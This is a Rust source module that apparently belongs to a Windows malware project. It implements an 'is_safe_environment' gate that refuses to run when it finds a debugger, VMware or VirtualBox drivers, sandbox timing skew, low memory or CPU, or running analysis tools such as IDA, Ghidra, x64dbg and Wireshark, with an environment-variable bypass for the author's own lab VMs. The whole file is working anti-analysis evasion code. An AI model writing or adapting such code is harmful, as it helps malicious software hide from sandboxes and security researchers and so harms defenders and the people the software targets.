use windows_sys::Win32::System::Diagnostics::Debug::*;
use windows_sys::Win32::System::SystemInformation::*;
use windows_sys::Win32::System::Threading::*;
use windows_sys::Win32::Foundation::*;

/// Check if we're in a safe environment to run.
/// 
/// If the environment variable `PC_LAB` is set to "1", all checks are bypassed.
/// This allows running on analysis VMs (FLARE, REMnux, etc.) for testing.
pub fn is_safe_environment() -> bool {
    // Lab mode bypass — set PC_LAB=1 on your test VM
    if std::env::var("PC_LAB").unwrap_or_default() == "1" {
        return true;
    }

    !debugger_present()
        && !vm_detected()
        && !sandbox_timing()
        && !low_resources()
        && !analysis_procs()
}

fn debugger_present() -> bool {
    unsafe {
        if IsDebuggerPresent() != 0 {
            return true;
        }
        let mut remote: BOOL = 0;
        CheckRemoteDebuggerPresent(GetCurrentProcess(), &mut remote);
        remote != 0
    }
}

fn vm_detected() -> bool {
    let markers = [
        "C:\\Windows\\System32\\drivers\\vmmouse.sys",
        "C:\\Windows\\System32\\drivers\\vmhgfs.sys",
        "C:\\Windows\\System32\\drivers\\VBoxMouse.sys",
        "C:\\Windows\\System32\\drivers\\VBoxGuest.sys",
    ];
    markers.iter().any(|p| std::path::Path::new(p).exists())
}

fn sandbox_timing() -> bool {
    let start = std::time::Instant::now();
    unsafe {
        Sleep(1500);
    }
    start.elapsed().as_millis() < 1300
}

fn low_resources() -> bool {
    unsafe {
        let mut ms: MEMORYSTATUSEX = std::mem::zeroed();
        ms.dwLength = std::mem::size_of::<MEMORYSTATUSEX>() as u32;
        GlobalMemoryStatusEx(&mut ms);
        if ms.ullTotalPhys < 2_000_000_000 {
            return true;
        }
        let mut si: SYSTEM_INFO = std::mem::zeroed();
        GetSystemInfo(&mut si);
        si.dwNumberOfProcessors < 2
    }
}

fn analysis_procs() -> bool {
    let bad = [
        "x64dbg.exe", "x32dbg.exe", "ollydbg.exe", "ida64.exe",
        "processhacker.exe", "procmon.exe", "procexp.exe",
        "wireshark.exe", "fiddler.exe", "dnspy.exe", "ghidra.exe",
    ];
    if let Some(output) =
        crate::utils::win32::run_hidden("tasklist", &["/FO", "CSV", "/NH"])
    {
        let lower = output.to_lowercase();
        return bad.iter().any(|b| lower.contains(b));
    }
    false
}
